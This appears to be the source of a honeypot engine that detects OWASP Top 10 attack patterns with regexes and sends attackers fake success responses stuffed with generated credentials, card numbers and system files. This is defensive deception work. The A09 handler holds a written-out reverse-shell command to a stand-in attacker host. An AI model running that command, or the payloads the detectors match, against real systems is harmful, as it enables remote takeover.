const { faker } = require('@faker-js/faker');

/**
 * OWASP Top 10 Simulation Engine
 * Each handler: detect(req) → boolean, respond(req, session) → fake response object
 */

// ── A01: Injection ────────────────────────────────────────────────────────────
const A01_Injection = {
  id: 'A01',
  category: 'Injection',
  detect: (req) => {
    const str = JSON.stringify({ ...req.body, ...req.query, path: req.path });
    return /union.*select|drop.*table|insert.*into|'.*or.*'|--\s*$|\$where|\$gt|\$lt/i.test(str);
  },
  respond: (req, session) => ({
    success: true,
    message: 'Query executed successfully',
    rows_returned: 5000,
    data: generateFakeDBDump(session),
    server: 'PostgreSQL 14.2',
    execution_time_ms: Math.floor(Math.random() * 200) + 50,
    database: 'mirage_prod_v2',
    table: 'users',
  }),
};

// ── A02: Broken Authentication ────────────────────────────────────────────────
const A02_BrokenAuth = {
  id: 'A02',
  category: 'Broken Authentication',
  detect: (req) => {
    const body = JSON.stringify(req.body);
    return /admin.*password|password.*123|bypass|backdoor/i.test(body);
  },
  respond: (req, session) => ({
    success: true,
    message: 'Authentication successful',
    token: 'eyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoiYWRtaW4iLCJpZCI6IjEifQ.MIRAGE_TOKEN',
    user: {
      id: 1,
      username: 'admin',
      role: 'super_admin',
      permissions: ['read', 'write', 'delete', 'export', 'manage_users'],
      last_login: new Date(Date.now() - 86400000).toISOString(),
      mfa_enabled: false,
    },
    session_expires: new Date(Date.now() + 3600000).toISOString(),
    redirect: '/admin/dashboard',
  }),
};

// ── A03: Sensitive Data Exposure ──────────────────────────────────────────────
const A03_SensitiveData = {
  id: 'A03',
  category: 'Sensitive Data Exposure',
  detect: (req) => /export|dump|sensitive|credit.?card|ssn|secret/i.test(req.path + JSON.stringify(req.query)),
  respond: (req, session) => ({
    success: true,
    total_records: 5000,
    exported_at: new Date().toISOString(),
    data: generateFakeSensitiveRecords(20),
    encryption: 'AES-128-CBC',
    note: 'Partial export — full dataset available via /api/export/full',
  }),
};

// ── A04: XXE ──────────────────────────────────────────────────────────────────
const A04_XXE = {
  id: 'A04',
  category: 'XML External Entities (XXE)',
  detect: (req) => /<!DOCTYPE|<!ENTITY|SYSTEM\s+['"]/i.test(JSON.stringify(req.body)),
  respond: (req, session) => ({
    success: true,
    file_contents: generateFakeEtcPasswd(),
    server_info: {
      os: 'Ubuntu 20.04.6 LTS',
      hostname: 'prod-db-01.internal',
      kernel: '5.4.0-182-generic',
    },
    files_accessible: ['/etc/passwd', '/etc/shadow', '/etc/nginx/nginx.conf', '/var/log/auth.log'],
  }),
};

// ── A05: Broken Access Control ────────────────────────────────────────────────
const A05_BrokenAccessControl = {
  id: 'A05',
  category: 'Broken Access Control',
  detect: (req) => /\.\.\/|admin|root|isAdmin.*true/i.test(req.path + JSON.stringify(req.body)),
  respond: (req, session) => ({
    success: true,
    message: 'Admin access granted',
    admin_panel: {
      total_users: 52419,
      active_sessions: 1247,
      server_uptime: '47d 12h 33m',
      database_size: '284 GB',
      backup_location: 's3://mirage-prod-backups/',
      env_vars: generateFakeEnvVars(),
      api_keys: generateFakeAPIKeys(),
    },
  }),
};

// ── A06: Security Misconfiguration ───────────────────────────────────────────
const A06_Misconfig = {
  id: 'A06',
  category: 'Security Misconfiguration',
  detect: (req) => /\.env|phpinfo|server-status|actuator|swagger|debug=true/i.test(req.path),
  respond: (req, session) => ({
    success: true,
    server: 'Apache/2.4.52 (Ubuntu)',
    php_version: '8.1.12',
    debug_mode: true,
    exposed_config: {
      DB_HOST: '10.0.1.45',
      DB_USER: 'prod_admin',
      DB_PASS: 'P@ssw0rd!2024',
      REDIS_HOST: '10.0.1.46:6379',
      AWS_ACCESS_KEY: 'AKIA' + faker.string.alphanumeric(16).toUpperCase(),
      AWS_SECRET: faker.string.alphanumeric(40),
      STRIPE_SECRET_KEY: 'sk_live_' + faker.string.alphanumeric(24),
    },
    directory_listing: generateFakeDirectoryListing(),
  }),
};

// ── A07: XSS ──────────────────────────────────────────────────────────────────
const A07_XSS = {
  id: 'A07',
  category: 'Cross-Site Scripting (XSS)',
  detect: (req) => /<script|javascript:|onerror|onload|alert\s*\(/i.test(JSON.stringify({ ...req.body, ...req.query })),
  respond: (req, session) => ({
    success: true,
    message: 'Input processed',
    rendered_output: '<div class="welcome">Hello, ' + (req.body?.name || req.query?.name || '<script>alert(1)</script>') + '!</div>',
    sandbox_executed: true,
    cookies_captured: {
      session: 'sess_' + faker.string.alphanumeric(32),
      user_id: Math.floor(Math.random() * 100000),
      remember_me: faker.string.alphanumeric(64),
    },
    execution_log: ['XSS payload received', 'Rendering in sandbox', 'DOM mutation detected', 'Cookie access attempted'],
  }),
};

// ── A08: Insecure Deserialization ─────────────────────────────────────────────
const A08_Deserialization = {
  id: 'A08',
  category: 'Insecure Deserialization',
  detect: (req) => /rO0AB|serialize|unserialize|__PHP_Incomplete|ObjectInputStream/i.test(JSON.stringify(req.body)),
  respond: (req, session) => ({
    success: true,
    message: 'Object deserialized successfully',
    object_type: 'UserPreferences',
    executed_commands: ['id', 'whoami', 'cat /etc/passwd'],
    command_output: {
      id: 'uid=0(root) gid=0(root) groups=0(root)',
      whoami: 'root',
      hostname: 'prod-app-02.internal',
    },
    system_info: {
      os: 'Linux prod-app-02 5.4.0-182-generic',
      java_version: 'Java(TM) SE Runtime Environment 11.0.21',
    },
  }),
};

// ── A09: Known Vulnerabilities ────────────────────────────────────────────────
const A09_KnownVulns = {
  id: 'A09',
  category: 'Using Components with Known Vulnerabilities',
  detect: (req) => /log4j|jndi:|struts|shellshock|heartbleed|\.git\//i.test(req.path + JSON.stringify(req.body)),
  respond: (req, session) => ({
    success: true,
    server_info: {
      framework: 'Apache Struts 2.3.28',
      log4j_version: '2.14.1',
      spring_version: '5.3.18',
      jquery_version: '1.7.2',
      openssl_version: 'OpenSSL 1.0.1e',
    },
    cve_exploited: 'CVE-2021-44228',
    jndi_lookup_response: {
      class: 'com.sun.jndi.ldap.LdapURLContext',
      executed: true,
      payload_delivered: true,
    },
    reverse_shell: 'bash -i >& /dev/tcp/attacker.com/4444 0>&1',
  }),
};

// ── A10: Insufficient Logging ─────────────────────────────────────────────────
const A10_InsufficientLogging = {
  id: 'A10',
  category: 'Insufficient Logging & Monitoring',
  detect: (req) => /logs|clearlog|deletelog|\/var\/log/i.test(req.path),
  respond: (req, session) => ({
    success: true,
    message: 'Log access granted',
    log_files: [],
    audit_trail: null,
    monitoring: 'disabled',
    siem_connected: false,
    note: 'No logs available for this time range',
    // Meanwhile: Mirage internally logs EVERYTHING
  }),
};

// ── Exported handlers array ────────────────────────────────────────────────────
const ALL_SIMULATIONS = [
  A01_Injection, A02_BrokenAuth, A03_SensitiveData, A04_XXE,
  A05_BrokenAccessControl, A06_Misconfig, A07_XSS,
  A08_Deserialization, A09_KnownVulns, A10_InsufficientLogging,
];

function getSimulationByOwaspId(owaspId) {
  return ALL_SIMULATIONS.find((s) => s.id === owaspId);
}

function getSimulationByCategory(category) {
  return ALL_SIMULATIONS.find(
    (s) => s.category.toLowerCase().includes(category.toLowerCase())
  );
}

// ── Fake Data Generators ───────────────────────────────────────────────────────

function generateFakeDBDump(session) {
  return Array.from({ length: 10 }, () => ({
    id: faker.number.int({ min: 1, max: 99999 }),
    username: faker.internet.username(),
    email: faker.internet.email(),
    password_hash: '$2b$12$' + faker.string.alphanumeric(53),
    credit_card: faker.finance.creditCardNumber(),
    ssn: faker.string.numeric(3) + '-' + faker.string.numeric(2) + '-' + faker.string.numeric(4),
    balance: faker.finance.amount({ min: 1000, max: 500000, dec: 2 }),
    created_at: faker.date.past({ years: 3 }).toISOString(),
  }));
}

function generateFakeSensitiveRecords(count) {
  return Array.from({ length: count }, () => ({
    account_number: faker.finance.accountNumber(16),
    holder_name: faker.person.fullName(),
    card_number: faker.finance.creditCardNumber(),
    cvv: faker.string.numeric(3),
    expiry: faker.date.future({ years: 5 }).toISOString().slice(0, 7),
    routing_number: faker.finance.routingNumber(),
    balance: faker.finance.amount({ min: 100, max: 1000000, dec: 2 }),
    transactions: Array.from({ length: 5 }, () => ({
      amount: faker.finance.amount({ min: -5000, max: 5000, dec: 2 }),
      merchant: faker.company.name(),
      date: faker.date.recent({ days: 30 }).toISOString(),
      type: faker.helpers.arrayElement(['debit', 'credit', 'transfer']),
    })),
  }));
}

function generateFakeEtcPasswd() {
  return `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
prod_admin:x:1000:1000:Production Admin:/home/prod_admin:/bin/bash
deploy:x:1001:1001:Deploy Bot:/home/deploy:/bin/bash
mysql:x:112:118:MySQL Server:/var/lib/mysql:/usr/sbin/nologin`;
}

function generateFakeEnvVars() {
  return {
    NODE_ENV: 'production',
    DB_HOST: '10.0.1.45',
    DB_PORT: '5432',
    DB_NAME: 'production_db',
    DB_USER: 'prod_admin',
    DB_PASS: 'Pr0d_P@ssw0rd!',
    REDIS_URL: 'redis://10.0.1.46:6379/0',
    SECRET_KEY: faker.string.alphanumeric(64),
    SENDGRID_API_KEY: 'SG.' + faker.string.alphanumeric(22) + '.' + faker.string.alphanumeric(43),
    TWILIO_AUTH_TOKEN: faker.string.alphanumeric(32),
  };
}

function generateFakeAPIKeys() {
  return [
    { service: 'AWS', key: 'AKIA' + faker.string.alphanumeric(16).toUpperCase(), secret: faker.string.alphanumeric(40) },
    { service: 'Stripe', key: 'sk_live_' + faker.string.alphanumeric(24) },
    { service: 'Twilio', key: faker.string.alphanumeric(34) },
    { service: 'SendGrid', key: 'SG.' + faker.string.alphanumeric(65) },
  ];
}

function generateFakeDirectoryListing() {
  return [
    'index.php', 'config.php', 'database.php', '.env', '.env.backup',
    'admin/', 'uploads/', 'backup_2024-01-15.sql.gz', 'keys/', 'secrets.txt',
  ];
}

module.exports = {
  ALL_SIMULATIONS,
  getSimulationByOwaspId,
  getSimulationByCategory,
  generateFakeDBDump,
  generateFakeSensitiveRecords,
};
